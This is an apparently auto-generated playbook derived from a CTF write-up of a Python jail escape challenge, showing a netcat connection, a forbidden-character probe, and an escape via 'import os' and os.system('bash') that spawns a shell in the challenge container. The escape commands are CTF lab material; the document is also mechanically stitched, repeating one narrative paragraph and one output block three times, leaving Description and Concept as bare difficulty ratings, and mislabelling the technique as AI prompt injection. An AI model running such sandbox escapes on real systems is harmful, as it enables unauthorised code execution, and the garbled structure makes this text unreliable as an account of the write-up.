# TheOnlyJail

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-78049162E3B11294`
> Repository: siunam321/CTF-Writeups
> Original path: Incognito-4.0/pyjail/TheOnlyJail/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Incognito-4.0/pyjail/TheOnlyJail/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `ai_prompt_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for TheOnlyJail and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Escape the jail
- Escape the jail (command 2)
- Escape the jail (command 3)

## Tools

netcat, python, docker

## Phases

### analysis: Escape the jail

In this challenge, we can connect to a docker instance: In a typical CTF pyjail challenge, we need to escape the restricted environment. First off, enumerate which characters are allowed: As you can see, many characters are forbidden. However, some characters are allowed: Hmm... If '() are allowed, can we import some Python libraries? Oh!! We can! Most importantly, we can execute OS commands!! Let's try to spawn a shell! Nice! We successfully break out the pyjail! Let's use find to find the flag

```bash
┌[siunam♥earth]-(~/ctf/Incognito-4.0/massive)-[2023.02.18|14:29:16(HKT)]
└> nc -nv {target_ip} 3333
(UNKNOWN) [{target_ip}] 3333 (?) open
Welcome to the IIITL Jail! Escape if you can
jail>
```

**Expected:** jail> import os
jail> os.system('id') 
uid=1000(ctf) gid=1000(ctf) groups=1000(ctf)
...
jail> os.system('bash')
whoami;hostname;id
ctf
32d84834a037
uid=1000(ctf) gid=1000(ctf) groups=1000(ctf)
ls -lah
total 72K
drwxr-xr-x   1 root root 4.0K Feb 18 05:03 .
drwxr-xr-x   1 root root 4.0K Feb 18 05:03 ..
-rwxr-xr-x   1 root root    0 Feb 18 05:03 .dockerenv
lrwxrwxrwx   1 root root    7 Jan 26 02:03 bin -> usr/bin
drwxr-xr-x   2 root root 4.0K Apr 18  2022 boot
drwxr-xr-x   5 root root  340 Feb 18 05:03 dev
drwxr-xr-x   1 root root 4.0K Feb 18 05:03 etc
drwxr-xr-x   1 root root 4.0K Feb 18 05:00 home
lrwxrwxrwx   1 root root    7 Jan 26 02:03 lib -> usr/lib
lrwxrwxrwx   1 root root    9 Jan 26 02:03 lib32 -> usr/lib32
lrwxrwxrwx   1 root root    9 Jan 26 02:03 lib64 -> usr/lib64
lrwxrwxrwx   1 root root   10 Jan 26 02:03 libx32 -> usr/libx32
drwxr-xr-x   2 root root 4.0K Jan 26 02:03 media
drwxr-xr-x   2 root root 4.0K Jan 26 02:03 mnt
drwxr-xr-x   2 root root 4.0K Jan 26 02:03 opt
dr-xr-xr-x 214 root root    0 Feb 18 05:03 proc
drwx------   2 root root 4.0K Jan 26 02:06 root

### analysis: Escape the jail (command 2)

In this challenge, we can connect to a docker instance: In a typical CTF pyjail challenge, we need to escape the restricted environment. First off, enumerate which characters are allowed: As you can see, many characters are forbidden. However, some characters are allowed: Hmm... If '() are allowed, can we import some Python libraries? Oh!! We can! Most importantly, we can execute OS commands!! Let's try to spawn a shell! Nice! We successfully break out the pyjail! Let's use find to find the flag

```bash
jail> !
Error: Error: forbidden character '!'
jail> @
Error: Error: forbidden character '@'
jail> #
Error: Error: forbidden character '#'
jail> $
Error: Error: forbidden character '$'
jail> %
Error: Error: forbidden character '%'
jail> ^
Error: Error: forbidden character '^'
jail>
```

**Expected:** jail> import os
jail> os.system('id') 
uid=1000(ctf) gid=1000(ctf) groups=1000(ctf)
...
jail> os.system('bash')
whoami;hostname;id
ctf
32d84834a037
uid=1000(ctf) gid=1000(ctf) groups=1000(ctf)
ls -lah
total 72K
drwxr-xr-x   1 root root 4.0K Feb 18 05:03 .
drwxr-xr-x   1 root root 4.0K Feb 18 05:03 ..
-rwxr-xr-x   1 root root    0 Feb 18 05:03 .dockerenv
lrwxrwxrwx   1 root root    7 Jan 26 02:03 bin -> usr/bin
drwxr-xr-x   2 root root 4.0K Apr 18  2022 boot
drwxr-xr-x   5 root root  340 Feb 18 05:03 dev
drwxr-xr-x   1 root root 4.0K Feb 18 05:03 etc
drwxr-xr-x   1 root root 4.0K Feb 18 05:00 home
lrwxrwxrwx   1 root root    7 Jan 26 02:03 lib -> usr/lib
lrwxrwxrwx   1 root root    9 Jan 26 02:03 lib32 -> usr/lib32
lrwxrwxrwx   1 root root    9 Jan 26 02:03 lib64 -> usr/lib64
lrwxrwxrwx   1 root root   10 Jan 26 02:03 libx32 -> usr/libx32
drwxr-xr-x   2 root root 4.0K Jan 26 02:03 media
drwxr-xr-x   2 root root 4.0K Jan 26 02:03 mnt
drwxr-xr-x   2 root root 4.0K Jan 26 02:03 opt
dr-xr-xr-x 214 root root    0 Feb 18 05:03 proc
drwx------   2 root root 4.0K Jan 26 02:06 root

### analysis: Escape the jail (command 3)

In this challenge, we can connect to a docker instance: In a typical CTF pyjail challenge, we need to escape the restricted environment. First off, enumerate which characters are allowed: As you can see, many characters are forbidden. However, some characters are allowed: Hmm... If '() are allowed, can we import some Python libraries? Oh!! We can! Most importantly, we can execute OS commands!! Let's try to spawn a shell! Nice! We successfully break out the pyjail! Let's use find to find the flag

```bash
*()='":.,
```

**Expected:** jail> import os
jail> os.system('id') 
uid=1000(ctf) gid=1000(ctf) groups=1000(ctf)
...
jail> os.system('bash')
whoami;hostname;id
ctf
32d84834a037
uid=1000(ctf) gid=1000(ctf) groups=1000(ctf)
ls -lah
total 72K
drwxr-xr-x   1 root root 4.0K Feb 18 05:03 .
drwxr-xr-x   1 root root 4.0K Feb 18 05:03 ..
-rwxr-xr-x   1 root root    0 Feb 18 05:03 .dockerenv
lrwxrwxrwx   1 root root    7 Jan 26 02:03 bin -> usr/bin
drwxr-xr-x   2 root root 4.0K Apr 18  2022 boot
drwxr-xr-x   5 root root  340 Feb 18 05:03 dev
drwxr-xr-x   1 root root 4.0K Feb 18 05:03 etc
drwxr-xr-x   1 root root 4.0K Feb 18 05:00 home
lrwxrwxrwx   1 root root    7 Jan 26 02:03 lib -> usr/lib
lrwxrwxrwx   1 root root    9 Jan 26 02:03 lib32 -> usr/lib32
lrwxrwxrwx   1 root root    9 Jan 26 02:03 lib64 -> usr/lib64
lrwxrwxrwx   1 root root   10 Jan 26 02:03 libx32 -> usr/libx32
drwxr-xr-x   2 root root 4.0K Jan 26 02:03 media
drwxr-xr-x   2 root root 4.0K Jan 26 02:03 mnt
drwxr-xr-x   2 root root 4.0K Jan 26 02:03 opt
dr-xr-xr-x 214 root root    0 Feb 18 05:03 proc
drwx------   2 root root 4.0K Jan 26 02:06 root

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Incognito-4.0/pyjail/TheOnlyJail/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Incognito-4.0/pyjail/TheOnlyJail/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
